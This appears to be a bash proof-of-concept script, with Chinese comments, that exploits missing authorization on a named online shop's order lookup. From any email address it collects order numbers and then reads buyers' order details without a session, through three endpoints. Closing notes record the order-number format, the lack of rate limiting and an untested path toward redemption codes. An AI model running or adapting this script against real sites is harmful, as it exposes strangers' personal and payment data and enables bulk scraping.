#!/usr/bin/env bash
# tuzifaka.net 订单枚举 + 详情越权读取 POC
# 合并自 task#12(finding 10) 与 task#16(finding 30) 两轮实测
# 用法: ./tuzifaka_order_enum.sh https://tuzifaka.net victim@example.com
set -u
T="${1:?usage: $0 <base_url> <email>}"
EMAIL="${2:?usage: $0 <base_url> <email>}"
UA='Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
JAR=$(mktemp)

echo "[*] 1) 匿名获取 CSRF token 与固定会话"
curl -sk --noproxy '*' -A "$UA" -c "$JAR" "$T/order-search" -o /tmp/tz_search.html
TOKEN=$(grep -oE 'name="_token"[^>]*value="[^"]+"' /tmp/tz_search.html | head -1 | sed -E 's/.*value="([^"]+)".*/\1/')
# 兼容 value 在 name 之前的写法
[ -z "$TOKEN" ] && TOKEN=$(grep -oE 'value="[^"]+"[^>]*name="_token"' /tmp/tz_search.html | head -1 | sed -E 's/value="([^"]+)".*/\1/')
if [ -z "$TOKEN" ]; then echo "[-] token 未取到：检查 /order-search 是否改版或需要 JS 渲染"; exit 1; fi
echo "    _token=$TOKEN"

echo "[*] 2) 仅凭邮箱查询订单号（无登录 / 无邮箱验证码 / 无归属校验）"
curl -sk --noproxy '*' -A "$UA" -b "$JAR" \
  -X POST "$T/search-order-by-email" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "_token=$TOKEN" \
  --data-urlencode "email=$EMAIL" \
  -o /tmp/tz_orders.html -w '    HTTP %{http_code}  %{size_download}B\n'

if grep -q '未找到相关订单' /tmp/tz_orders.html; then
  echo "[-] 该邮箱无订单（阴性结果本身即对照：说明按邮箱精确定位而非泛匹配）"
fi

# 订单号形如 TG-1110TZ240BATV7V / ID-1110TZ240CUTWFK
SNS=$(grep -oE '(TG|ID)-[0-9A-Z]{8,}' /tmp/tz_orders.html | sort -u)
echo "[+] 命中订单号:"; echo "$SNS" | sed 's/^/    /'

echo "[*] 3) 无 Cookie 直读订单详情（订单号即唯一凭据）"
for sn in $SNS; do
  echo "--- $sn  [GET /detail-order-sn]"
  curl -sk --noproxy '*' -A "$UA" "$T/detail-order-sn/$sn" \
    | grep -oE '(下单邮箱|订单名称|实际支付价格|订单状态|支付方式|订单创建时间)[^<]{0,80}' | head -8
  echo "--- $sn  [POST /search-order-by-sn]"
  curl -sk --noproxy '*' -A "$UA" -X POST "$T/search-order-by-sn" \
    --data-urlencode "_token=$TOKEN" --data-urlencode "order_sn=$sn" \
    | grep -oE '(下单邮箱|订单名称|实际支付价格|订单状态)[^<]{0,80}' | head -4
  echo "--- $sn  [GET /t/ 进度页]"
  curl -sk --noproxy '*' -A "$UA" "$T/t/$sn" \
    | grep -oE '(订单号|下单时间|实付)[^<]{0,60}' | head -6
done

rm -f "$JAR"

# ============================================================
# 实测结论（两轮一致，2026-11-09 / 2026-11-10）
# ------------------------------------------------------------
# 入口: GET  /order-search                 -> 200，页面含 form action=/search-order-by-email
#                                           与 hidden _token（仅防 CSRF，不做身份校验）
# 枚举: POST /search-order-by-email        -> 200，body=_token=..&email=<任意邮箱>
#                                           回列表；阴性对照（随机邮箱）-> 200「未找到相关订单！」
# 详情: GET  /detail-order-sn/<SN>         -> 200 约 21KB；无 Cookie
#       POST /search-order-by-sn           -> order_sn=<SN> + _token，200 同详情
#       GET  /t/<SN>                       -> 200 约 5.5KB 订单进度页
# 回显: 下单邮箱 / 订单名称 / 实际支付价格 / 订单状态 / 支付方式 / 订单创建时间
#
# 订单号结构: <TG|ID>-<MMDD><邮箱前缀大写><5位随机>
#             tz240b -> TZ240B, tz240c -> TZ240C；大小写不敏感
#             不支持前缀/LIKE 模糊（TG-1110TZ240B -> 订单不存在），需完整 SN
#
# 批量性: 同一邮箱连续 5 次 POST，5/5 HTTP 200（3.1–3.8s），
#         无 429 / 无图形验证码 / 无账号锁定
#
# 边界: 已付款单的兑换凭证是否在详情页明文渲染，两轮样本均为已过期未付款单，未实测。
# ============================================================